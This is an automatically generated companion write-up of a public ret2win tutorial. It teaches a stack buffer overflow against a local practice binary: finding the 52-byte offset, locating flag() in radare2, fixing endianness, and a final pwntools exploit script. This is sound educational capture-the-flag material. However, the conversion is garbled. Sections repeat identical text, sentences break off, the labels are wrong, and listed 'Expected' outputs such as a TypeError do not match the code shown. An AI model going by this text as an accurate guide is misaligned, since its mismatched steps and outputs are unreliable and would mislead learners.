# ret2win

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-0C008104FA82CE3E`
> Repository: ir0nstone/cybersec-notes
> Original path: binexp/stack/ret2win.md
> Source: https://github.com/ir0nstone/cybersec-notes/blob/9606cbb4d8cbef2cc7f33cc85e3391d218e576fa/binexp/stack/ret2win.md
> License: GPL
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** Unknown
**Difficulty:** 

## Description

This can be found using simple trial and error; if we send a variable numbers of characters, we can use the Segmentation Fault message, in combination with radare2, to tell when we overwrote EIP. There is a better way to do it than simple brute force (we'll cover this in the next post), but it'll do for now. {% hint style="info" %} You may get a segmentation fault for reasons other than overwriting EIP; use a debugger to make sure the padding is correct. {% endhint %} We get an offset of 52 bytes.

## Concept

This can be found using simple trial and error; if we send a variable numbers of characters, we can use the Segmentation Fault message, in combination with radare2, to tell when we overwrote EIP. There is a better way to do it than simple brute force (we'll cover this in the next post), but it'll do for now. {% hint style="info" %} You may get a segmentation fault for reasons other than overwriting EIP; use a debugger to make sure the padding is correct. {% endhint %} We get an offset of 52 bytes.

## Objective

Reproduce the documented solution for ret2win and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Finding the Address
- Using the Information
- Putting it Together
- Putting it Together (command 2)

## Tools

python, pwntools, file, radare2

## Phases

### analysis: Finding the Address

Now we need to find the address of the flag() function in the binary. This is simple. {% hint style="info" %} afl stands for Analyse Functions List {% endhint %} The flag() function is at 0x080491c3.

```bash
r2 -d -A vuln
afl
[...]
0x080491c3    1 43           sym.flag
[...]
```

### analysis: Using the Information

The final piece of the puzzle is to work out how we can send the address we want. If you think back to the introduction, the As that we sent became 0x41 - which is the ASCII code of A. So the solution is simple - let's just find the characters with ascii codes 0x08, 0x04, 0x91 and 0xc3. This is a lot simpler than you might think, because we can specify them in python as hex: And that makes it much easier.

```python
address = '\x08\x04\x91\xc3'
```

### analysis: Putting it Together

Now we know the padding and the value, let's exploit the binary! We can use pwntools to interface with the binary (check out the pwntools posts for a more in-depth look). If you run this, there is one small problem: it won't work. Why? Let's check with a debugger. We'll put in a pause() to give us time to attach radare2 onto the process. Now let's run the script with python3 exploit.py and then open up a new terminal window. By providing the PID of the process, radare2 hooks onto it. Let's break

```python
from pwn import *        # This is how we import pwntools

p = process('./vuln')    # We're starting a new process

payload = 'A' * 52
payload += '\x08\x04\x91\xc3'

p.clean()                # Receive all the text

p.sendline(payload)

log.info(p.clean())      # Output the "Exploited!" string to know we succeeded
```

**Expected:** [0x08049172]> db 0x080491aa
[0x08049172]> dc

>

hit breakpoint at: 80491aa
[0x080491aa]> pxw @ esp
0xffdb0f7c  0xc3910408 [...]
[...]

### analysis: Putting it Together (command 2)

Now we know the padding and the value, let's exploit the binary! We can use pwntools to interface with the binary (check out the pwntools posts for a more in-depth look). If you run this, there is one small problem: it won't work. Why? Let's check with a debugger. We'll put in a pause() to give us time to attach radare2 onto the process. Now let's run the script with python3 exploit.py and then open up a new terminal window. By providing the PID of the process, radare2 hooks onto it. Let's break

```python
from pwn import *

p = process('./vuln')

payload = b'A' * 52
payload += '\x08\x04\x91\xc3'

log.info(p.clean())

pause()        # add this in

p.sendline(payload)

log.info(p.clean())
```

**Expected:** [0x08049172]> db 0x080491aa
[0x08049172]> dc

>

hit breakpoint at: 80491aa
[0x080491aa]> pxw @ esp
0xffdb0f7c  0xc3910408 [...]
[...]

### analysis: Putting it Together (command 3)

Now we know the padding and the value, let's exploit the binary! We can use pwntools to interface with the binary (check out the pwntools posts for a more in-depth look). If you run this, there is one small problem: it won't work. Why? Let's check with a debugger. We'll put in a pause() to give us time to attach radare2 onto the process. Now let's run the script with python3 exploit.py and then open up a new terminal window. By providing the PID of the process, radare2 hooks onto it. Let's break

```bash
r2 -d -A $(pidof vuln)
```

**Expected:** [0x08049172]> db 0x080491aa
[0x08049172]> dc

>

hit breakpoint at: 80491aa
[0x080491aa]> pxw @ esp
0xffdb0f7c  0xc3910408 [...]
[...]

### analysis: Finding the Endianness

radare2 comes with a nice tool called rabin2 for binary analysis: So our binary is little-endian.

**Expected:** $ rabin2 -I vuln
[...]
endian   little
[...]

### analysis: Accounting for Endianness

The fix is simple - reverse the address (you can also remove the pause()) If you run this now, it will work: And wham, you've called the flag() function! Congrats!

```python
payload += '\x08\x04\x91\xc3'[::-1]
```

### analysis: Accounting for Endianness (command 2)

The fix is simple - reverse the address (you can also remove the pause()) If you run this now, it will work: And wham, you've called the flag() function! Congrats!

```bash
python3 tutorial.py
[+] Starting local process './vuln': pid 2290
[*] Overflow me
[*] Exploited!!!!!
```

### analysis: Pwntools and Endianness

Unsurprisingly, you're not the first person to have thought "could they possibly make endianness simpler" - luckily, pwntools has a built-in p32() function ready for use! becomes Much simpler, right? The only caveat is that it returns bytes rather than a string, so you have to make the padding a byte string: Otherwise you will get a

```python
payload += '\x08\x04\x91\xc3'[::-1]
```

**Expected:** TypeError: can only concatenate str (not "bytes") to str

### analysis: Pwntools and Endianness (command 2)

Unsurprisingly, you're not the first person to have thought "could they possibly make endianness simpler" - luckily, pwntools has a built-in p32() function ready for use! becomes Much simpler, right? The only caveat is that it returns bytes rather than a string, so you have to make the padding a byte string: Otherwise you will get a

```python
payload += p32(0x080491c3)
```

**Expected:** TypeError: can only concatenate str (not "bytes") to str

### analysis: Pwntools and Endianness (command 3)

Unsurprisingly, you're not the first person to have thought "could they possibly make endianness simpler" - luckily, pwntools has a built-in p32() function ready for use! becomes Much simpler, right? The only caveat is that it returns bytes rather than a string, so you have to make the padding a byte string: Otherwise you will get a

```python
payload = b'A' * 52        # Notice the "b"
```

**Expected:** TypeError: can only concatenate str (not "bytes") to str

### exploitation: Final Exploit

Perform the documented Final Exploit step.

```python
from pwn import *            # This is how we import pwntools

p = process('./vuln')        # We're starting a new process

payload = b'A' * 52
payload += p32(0x080491c3)   # Use pwntools to pack it

log.info(p.clean())          # Receive all the text
p.sendline(payload)

log.info(p.clean())          # Output the "Exploited!" string to know we succeeded
```

## Source

- Repository: `ir0nstone/cybersec-notes`
- Path: `binexp/stack/ret2win.md`
- Commit: `9606cbb4d8cbef2cc7f33cc85e3391d218e576fa`
- URL: https://github.com/ir0nstone/cybersec-notes/blob/9606cbb4d8cbef2cc7f33cc85e3391d218e576fa/binexp/stack/ret2win.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
